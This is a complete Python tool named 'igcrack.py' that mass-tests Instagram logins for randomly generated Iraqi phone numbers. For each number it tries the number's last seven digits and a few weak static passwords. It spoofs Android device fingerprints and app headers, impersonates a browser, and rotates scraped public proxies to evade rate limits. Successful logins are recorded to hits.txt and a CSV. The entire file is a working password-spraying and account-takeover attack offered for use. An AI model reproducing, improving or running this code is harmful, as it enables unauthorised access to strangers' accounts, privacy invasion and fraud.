#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
igcrack.py — Instagram account checker for Iraqi numbers (CLI)

    pip install requests
    pip install curl_cffi      # strongly recommended
    python igcrack.py
"""

import csv
import json
import os
import random
import re
import secrets
import sys
import threading
import time
import uuid
from datetime import datetime
from pathlib import Path
from queue import Queue, Empty
from concurrent.futures import ThreadPoolExecutor

try:
    from curl_cffi import requests as http
    _IMPERSONATE = True
except ImportError:
    import requests as http
    _IMPERSONATE = False

if os.name == "nt":
    os.system("")


# ═══════════════════════ colors ═══════════════════════
class C:
    R = "\033[0m"; B = "\033[1m"; D = "\033[2m"
    CY = "\033[96m"; MG = "\033[95m"; GR = "\033[92m"
    RD = "\033[91m"; YL = "\033[93m"; BL = "\033[94m"; WH = "\033[97m"


def clr(t, c):
    return f"{c}{t}{C.R}"


# ═══════════════════════ constants ═══════════════════════
API = "https://i.instagram.com/api/v1"
APP_ID = "567067343352427"
ASBD_ID = "129477"
BLOKS_VERSION = "e2e8c2c0f8a4e3a2f4b9f1f0a8f8f8f8"
APP_VERSIONS = ["269.0.0.18.75", "275.0.0.27.98", "282.0.0.19.114"]

STATIC_PASSWORDS = ["1122334455", "1234512345", "1234554321"]

# Iraqi mobile prefixes: 0750/0751 Asiacell, 0770/0771 Korek, 0780/0781 Korek
PREFIXES = ["750", "751", "770", "771", "780", "781"]

DEVICE_POOL = [
    {"manufacturer": "samsung", "model": "SM-A525F", "device": "a52q", "cpu": "qcom",
     "resolution": "1080x2400", "dpi": "480dpi", "android_version": 30, "android_release": "11.0.0"},
    {"manufacturer": "samsung", "model": "SM-G991B", "device": "o1s", "cpu": "exynos2100",
     "resolution": "1080x2400", "dpi": "480dpi", "android_version": 31, "android_release": "12.0.0"},
    {"manufacturer": "Xiaomi", "model": "M2101K6G", "device": "sweet", "cpu": "qcom",
     "resolution": "1080x2400", "dpi": "440dpi", "android_version": 30, "android_release": "11.0.0"},
    {"manufacturer": "HUAWEI", "model": "MAR-LX1A", "device": "HWMAR", "cpu": "kirin710",
     "resolution": "1080x2340", "dpi": "480dpi", "android_version": 29, "android_release": "10.0.0"},
    {"manufacturer": "OPPO", "model": "CPH2207", "device": "OP4BAF", "cpu": "qcom",
     "resolution": "1080x2400", "dpi": "480dpi", "android_version": 30, "android_release": "11.0.0"},
    {"manufacturer": "OnePlus", "model": "LE2123", "device": "OnePlus9Pro", "cpu": "qcom",
     "resolution": "1440x3216", "dpi": "560dpi", "android_version": 31, "android_release": "12.0.0"},
]

PROXY_SOURCES = [
    "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=http&timeout=5000&country=all&ssl=all&anonymity=all",
    "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt",
    "https://raw.githubusercontent.com/clarketm/proxy-list/master/proxy-list-raw.txt",
    "https://proxy-list.download/api/v1/get?type=http",
    "https://raw.githubusercontent.com/proxifly/free-proxy-list/main/proxies/protocols/http/data.txt",
    "https://raw.githubusercontent.com/vakhov/fresh-proxy-list/master/http.txt",
    "https://raw.githubusercontent.com/zloi-user/hideip.me/main/http.txt",
]

SEED_PROXIES = [
    "45.155.68.129:8133", "103.152.112.145:80", "47.91.65.23:3128",
    "8.219.97.248:80", "103.149.162.194:80", "194.233.69.89:443",
]

FAIL_LIMIT = 3          # consecutive failures before a proxy is dropped


# ═══════════════════════ fingerprint ═══════════════════════
class Identity:
    def __init__(self):
        self.device_id = str(uuid.uuid4())
        self.android_id = "android-" + secrets.token_hex(8)
        self.phone_id = str(uuid.uuid4())
        self.adid = str(uuid.uuid4())
        self.uuid = str(uuid.uuid4())
        self.machine_id = secrets.token_hex(12)
        self.waterfall_id = str(uuid.uuid4())
        self.dev = random.choice(DEVICE_POOL)
        self.app_version = random.choice(APP_VERSIONS)

    def ua(self):
        d = self.dev
        return (f"Instagram {self.app_version} Android ({d['android_version']}/{d['android_release']}; "
                f"{d['dpi']}; {d['resolution']}; {d['manufacturer']}; {d['model']}; "
                f"{d['device']}; {d['cpu']}; en_US; {random.randint(200000000, 600000000)})")


def jazoest(v):
    return "2" + str(sum(ord(c) for c in v))


def headers(i, csrf):
    return {
        "User-Agent": i.ua(),
        "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
        "X-IG-App-ID": APP_ID, "X-ASBD-ID": ASBD_ID, "X-Bloks-Version-Id": BLOKS_VERSION,
        "X-IG-Device-ID": i.device_id, "X-IG-Android-ID": i.android_id,
        "X-IG-Capabilities": "3brTvwE=", "X-IG-Connection-Type": "WIFI",
        "X-IG-Bandwidth-TotalBytes-B": str(random.randint(200000, 900000)),
        "X-IG-Bandwidth-TotalTime-MS": str(random.randint(200, 900)),
        "X-IG-Bandwidth-Speed-KBPS": str(round(random.uniform(800, 6000), 3)),
        "X-IG-WWW-Claim": "0", "X-CSRFToken": csrf,
        "X-Pigeon-Session-Id": str(uuid.uuid4()),
        "X-Pigeon-Rawclienttime": f"{time.time():.3f}",
        "Accept-Language": "en-US,en;q=0.9", "Accept-Encoding": "gzip, deflate",
        "Host": "i.instagram.com", "Connection": "keep-alive",
        "X-IG-Connection-Speed": f"{random.randint(1000, 7000)}kbps",
        "X-IG-Request-Elapsed-Time-MS": str(random.randint(50, 400)),
        "X-IG-App-Startup-Country": "IQ",
    }


def payload(phone, pw, i, csrf, n):
    return {
        "username": phone, "enc_password": f"#PWD_INSTAGRAM_BASIC:0:{pw}",
        "device_id": i.android_id, "guid": i.uuid, "phone_id": i.phone_id,
        "adid": i.adid, "machine_id": i.machine_id, "waterfall_id": i.waterfall_id,
        "_uuid": i.uuid, "_csrftoken": csrf, "jazoest": jazoest(i.device_id),
        "login_attempt_count": str(n),
        "country_codes": '[{"country_code":"964","source":["default"]}]',
        "google_tokens": "[]",
    }


# ═══════════════════════ proxy manager ═══════════════════════
class ProxyManager:
    def __init__(self):
        self.lock = threading.Lock()
        self.alive = []
        self.dead = set()
        self.fails = {}
        self.idx = 0
        self.enabled = True
        self.validated = False

    def load_file(self, path="proxies.txt"):
        p = Path(path)
        if not p.exists():
            return 0
        got = [l.strip() for l in p.read_text().splitlines()
               if re.fullmatch(r"\d{1,3}(?:\.\d{1,3}){3}:\d{2,5}", l.strip())]
        with self.lock:
            self.alive = list(dict.fromkeys(self.alive + got))
        return len(got)

    def fetch(self, on_msg=print):
        found = set(SEED_PROXIES)
        for url in PROXY_SOURCES:
            try:
                r = http.get(url, timeout=20)
                for line in r.text.splitlines():
                    s = line.strip()
                    if re.fullmatch(r"\d{1,3}(?:\.\d{1,3}){3}:\d{2,5}", s):
                        found.add(s)
            except Exception:
                pass
        with self.lock:
            self.alive = list(dict.fromkeys(self.alive + sorted(found)))
        self.validated = False
        on_msg(clr(f"  + {len(self.alive)} proxies loaded", C.GR))
        return len(self.alive)

    def validate(self, workers=100, on_msg=print):
        with self.lock:
            pool = list(self.alive)
        if not pool:
            return 0
        ok = []

        def chk(px):
            try:
                r = http.get("https://i.instagram.com/api/v1/", timeout=6,
                             proxies={"http": f"http://{px}", "https": f"http://{px}"})
                if r.status_code < 500:
                    return px
            except Exception:
                pass
            return None

        on_msg(clr(f"  testing {len(pool)} proxies ...", C.YL))
        with ThreadPoolExecutor(max_workers=workers) as ex:
            for res in ex.map(chk, pool):
                if res:
                    ok.append(res)
        with self.lock:
            self.alive = ok
            self.dead.clear()
            self.fails.clear()
            self.validated = True
        on_msg(clr(f"  + {len(ok)} alive / {len(pool) - len(ok)} dropped", C.GR))
        return len(ok)

    def next(self):
        if not self.enabled:
            return None
        with self.lock:
            n = len(self.alive)
            if not n:
                return None
            for _ in range(n):
                p = self.alive[self.idx % n]
                self.idx += 1
                if p not in self.dead:
                    return p
            return None

    def report_ok(self, p):
        if not p:
            return
        with self.lock:
            self.fails[p] = 0

    def report_fail(self, p):
        if not p:
            return
        with self.lock:
            self.fails[p] = self.fails.get(p, 0) + 1
            if self.fails[p] >= FAIL_LIMIT:
                self.dead.add(p)

    def count(self):
        with self.lock:
            return len(self.alive) - len(self.dead)


# ═══════════════════════ login ═══════════════════════
def attempt(phone, pw, n, proxy):
    i = Identity()
    s = http.Session(impersonate="chrome") if _IMPERSONATE else http.Session()
    if proxy:
        s.proxies = {"http": f"http://{proxy}", "https": f"http://{proxy}"}
    try:
        s.headers.update({"User-Agent": i.ua()})
        r0 = s.get("https://www.instagram.com/", timeout=25)
        csrf = s.cookies.get("csrftoken")
        if not csrf:
            m = re.search(r'"csrf_token":"([^"]+)"', r0.text or "")
            csrf = m.group(1) if m else secrets.token_hex(16)
        time.sleep(random.uniform(1.0, 3.0))
        r = s.post(f"{API}/accounts/login/", data=payload(phone, pw, i, csrf, n),
                   headers=headers(i, csrf), timeout=35)
        try:
            d = r.json()
        except Exception:
            d = {}
        err = (d.get("error_type") or "").lower()
        msg = (d.get("message") or "").lower()

        if r.status_code == 200 and d.get("logged_in_user"):
            return "HIT", d["logged_in_user"].get("username", ""), s.cookies.get_dict()
        if err == "bad_password":
            return "FAIL", "", None
        if err == "two_factor_required":
            return "2FA", "", None
        if err == "challenge_required" or d.get("challenge") or err == "checkpoint_required":
            ch = d.get("challenge") or {}
            return "CHALLENGE", (ch.get("url", "") if isinstance(ch, dict) else ""), None
        if err in ("rate_limit_error", "please_wait_a_few_minutes") or "wait a few minutes" in msg:
            return "WAIT", "", None
        if r.status_code == 429:
            return "BLOCKED", "", None
        return "ERROR", f"{r.status_code} {err or msg[:80]}", None
    except Exception as e:
        # network level failure -> proxy is probably dead
        return "NETERR", type(e).__name__, None
    finally:
        s.close()


# ═══════════════════════ banner ═══════════════════════
LOGO = r"""
 ██╗ ██████╗     ██████╗██╗     ██╗
 ██║██╔════╝    ██╔════╝██║     ██║
 ██║██║  ███╗   ██║     ██║     ██║
 ██║██║   ██║   ██║     ██║     ██║
 ██║╚██████╔╝   ╚██████╗███████╗██║
 ╚═╝ ╚═════╝     ╚═════╝╚══════╝╚═╝
"""


def banner():
    os.system("cls" if os.name == "nt" else "clear")
    for line in LOGO.strip("\n").split("\n"):
        print(clr(line, C.MG))
    print(clr("      -- INSTAGRAM IRAQI CHECKER --", C.CY))
    print(clr("           mobile API  |  v3.0", C.D))
    print(clr("  " + "-" * 52, C.D))


# ═══════════════════════ state ═══════════════════════
class Stats:
    def __init__(self):
        self.lock = threading.Lock()
        self.done = 0
        self.net = 0
        self.hits = []

    def bump(self, net=False):
        with self.lock:
            self.done += 1
            if net:
                self.net += 1

    def hit(self, phone, pw, user):
        with self.lock:
            self.hits.append((phone, pw, user))


CFG = {
    "count": 100,
    "threads": 4,
    "delay": 30,
    "jitter": 30,
    "gap": 60,
    "max_attempts": 4,
    "retries": 3,
    "prefixes": PREFIXES,
}

PM = ProxyManager()
STATS = Stats()
CSV_LOCK = threading.Lock()
OUT = Path("results.csv")


def write_row(row):
    with CSV_LOCK:
        new = not OUT.exists()
        with OUT.open("a", newline="", encoding="utf-8") as f:
            w = csv.writer(f)
            if new:
                w.writerow(["phone", "password", "status", "extra", "time"])
            w.writerow(row + [datetime.now().isoformat(timespec="seconds")])


def gen_job():
    pfx = random.choice(CFG["prefixes"])
    tail = "".join(random.choices("0123456789", k=7))
    phone = "+964" + pfx + tail
    pws = [tail] + [p for p in STATIC_PASSWORDS if p != tail]
    return phone, pws[: CFG["max_attempts"]]


def worker(q):
    while True:
        try:
            phone, pws = q.get_nowait()
        except Empty:
            return

        for n, pw in enumerate(pws, 1):
            status, extra = "NETERR", "no proxy"
            for _ in range(CFG["retries"] + 1):
                proxy = PM.next()
                status, extra, _c = attempt(phone, pw, n, proxy)
                if status != "NETERR":
                    PM.report_ok(proxy)
                    break
                PM.report_fail(proxy)

            if status == "NETERR":
                STATS.bump(net=True)
                print(f"  {clr('NETFAIL'.ljust(9), C.RD)} {phone}  {clr(pw, C.WH)}  "
                      f"no working proxy")
                continue

            tag = {"HIT": C.GR, "2FA": C.CY, "CHALLENGE": C.YL,
                   "FAIL": C.D, "WAIT": C.BL, "BLOCKED": C.RD, "ERROR": C.RD}[status]
            print(f"  {clr(status.ljust(9), tag)} {phone}  {clr(pw, C.WH)}  {extra[:40]}")
            write_row([phone, pw, status, extra])
            STATS.bump()

            if status == "HIT":
                STATS.hit(phone, pw, extra)
                with Path("hits.txt").open("a") as f:
                    f.write(f"{phone}:{pw} -> @{extra}\n")
                break
            if status in ("2FA", "CHALLENGE", "BLOCKED"):
                break
            if status == "WAIT":
                time.sleep(420)
            elif n < len(pws):
                time.sleep(CFG["delay"] + random.uniform(0, CFG["jitter"]))

        q.task_done()


def run_batch(numbers=None, total=None):
    q = Queue()
    if numbers:
        for phone in numbers:
            tail = re.sub(r"\D", "", phone)[-7:]
            q.put((phone, ([tail] + STATIC_PASSWORDS)[: CFG["max_attempts"]]))
        total = len(numbers)
    else:
        for _ in range(total):
            q.put(gen_job())

    if PM.count() and not PM.validated:
        PM.validate()
    if not PM.count():
        print(clr("  ! no proxies - running on your own IP", C.YL))

    print(clr(f"\n  > {total} accounts | {CFG['threads']} threads | "
              f"{PM.count()} proxies\n", C.CY))
    threads = [threading.Thread(target=worker, args=(q,), daemon=True)
               for _ in range(CFG["threads"])]
    for t in threads:
        t.start()
    try:
        for t in threads:
            while t.is_alive():
                t.join(1)
    except KeyboardInterrupt:
        print(clr("\n  stopped.", C.YL))

    print(clr(f"\n  done - {STATS.done} attempts | {len(STATS.hits)} hits"
              f" | {STATS.net} network fails", C.GR))
    if STATS.hits:
        print(clr("\n  -- HITS --", C.GR))
        for ph, pw, u in STATS.hits:
            print(f"  {ph}:{pw}  @{u}")
    print()


# ═══════════════════════ menus ═══════════════════════
def ask(msg, default):
    v = input(clr(f"  {msg} [{default}]: ", C.CY)).strip()
    return int(v) if v.isdigit() else default


def menu_settings():
    while True:
        banner()
        print(clr("  -- SETTINGS --", C.YL))
        print(f"  1) accounts to generate : {clr(CFG['count'], C.WH)}")
        print(f"  2) threads              : {clr(CFG['threads'], C.WH)}")
        print(f"  3) delay (sec)          : {clr(CFG['delay'], C.WH)}")
        print(f"  4) jitter               : {clr(CFG['jitter'], C.WH)}")
        print(f"  5) attempts per account : {clr(CFG['max_attempts'], C.WH)}")
        print(f"  6) proxy retries        : {clr(CFG['retries'], C.WH)}")
        print(f"  7) prefixes             : {clr(','.join(CFG['prefixes']), C.WH)}")
        print("  8) back")
        c = input(clr("  > ", C.MG)).strip()
        if c == "1": CFG["count"] = ask("count", CFG["count"])
        elif c == "2": CFG["threads"] = max(1, ask("threads", CFG["threads"]))
        elif c == "3": CFG["delay"] = ask("delay", CFG["delay"])
        elif c == "4": CFG["jitter"] = ask("jitter", CFG["jitter"])
        elif c == "5": CFG["max_attempts"] = min(4, max(1, ask("attempts", CFG["max_attempts"])))
        elif c == "6": CFG["retries"] = max(0, ask("retries", CFG["retries"]))
        elif c == "7":
            s = input(clr("  prefixes (comma separated): ", C.CY)).strip()
            if s: CFG["prefixes"] = [x.strip().lstrip("0") for x in s.split(",") if x.strip()]
        elif c == "8": return


def menu_proxy():
    while True:
        banner()
        print(clr("  -- PROXIES --", C.YL))
        print(f"  loaded: {clr(PM.count(), C.WH)} | enabled: {clr(PM.enabled, C.WH)} | "
              f"validated: {clr(PM.validated, C.WH)}")
        print("  1) fetch public list")
        print("  2) load proxies.txt")
        print("  3) test & filter")
        print("  4) enable / disable")
        print("  5) clear all")
        print("  6) back")
        c = input(clr("  > ", C.MG)).strip()
        if c == "1": PM.fetch()
        elif c == "2": print(clr(f"  {PM.load_file()} loaded", C.GR))
        elif c == "3": PM.validate()
        elif c == "4": PM.enabled = not PM.enabled
        elif c == "5":
            PM.alive = []; PM.dead.clear(); PM.validated = False
        elif c == "6": return
        time.sleep(0.6)


def menu():
    while True:
        banner()
        print(f"  proxies: {clr(PM.count(), C.WH)}   threads: {clr(CFG['threads'], C.WH)}\n")
        print("  1) " + clr("start with generated numbers", C.GR))
        print("  2) load from file (phones.txt)")
        print("  3) paste numbers")
        print("  4) settings")
        print("  5) proxies")
        print("  0) exit")
        c = input(clr("\n  > ", C.MG)).strip()

        if c == "1":
            n = ask("how many accounts", CFG["count"])
            if not PM.count():
                PM.load_file()
            run_batch(total=n)
            input(clr("  Enter to go back...", C.D))
        elif c == "2":
            p = Path(input(clr("  file name: ", C.CY)).strip() or "phones.txt")
            if not p.exists():
                print(clr("  file not found", C.RD)); time.sleep(1.5); continue
            nums = []
            for l in p.read_text().splitlines():
                d = re.sub(r"\D", "", l)
                if d.startswith("964") and len(d) == 13:
                    nums.append("+" + d)
            if not nums:
                print(clr("  no valid numbers", C.RD)); time.sleep(1.5); continue
            run_batch(numbers=nums)
            input(clr("  Enter to go back...", C.D))
        elif c == "3":
            print(clr("  numbers (space/newline separated, empty line to finish):", C.CY))
            raw = []
            while True:
                l = input("  ")
                if not l.strip():
                    break
                raw.append(l)
            nums = []
            for chunk in raw:
                for tok in chunk.split():
                    d = re.sub(r"\D", "", tok)
                    if d.startswith("964") and len(d) == 13:
                        nums.append("+" + d)
            if nums:
                run_batch(numbers=nums)
            input(clr("  Enter to go back...", C.D))
        elif c == "4":
            menu_settings()
        elif c == "5":
            menu_proxy()
        elif c == "0":
            banner()
            print(clr("  bye.\n", C.MG))
            return


if __name__ == "__main__":
    print(clr(f"  HTTP layer: {'curl_cffi' if _IMPERSONATE else 'requests'}", C.D))
    if not _IMPERSONATE:
        print(clr("  ! install curl_cffi for fewer blocks: pip install curl_cffi", C.YL))
    time.sleep(1)
    PM.load_file()
    try:
        menu()
    except KeyboardInterrupt:
        print(clr("\n  exited.", C.MG))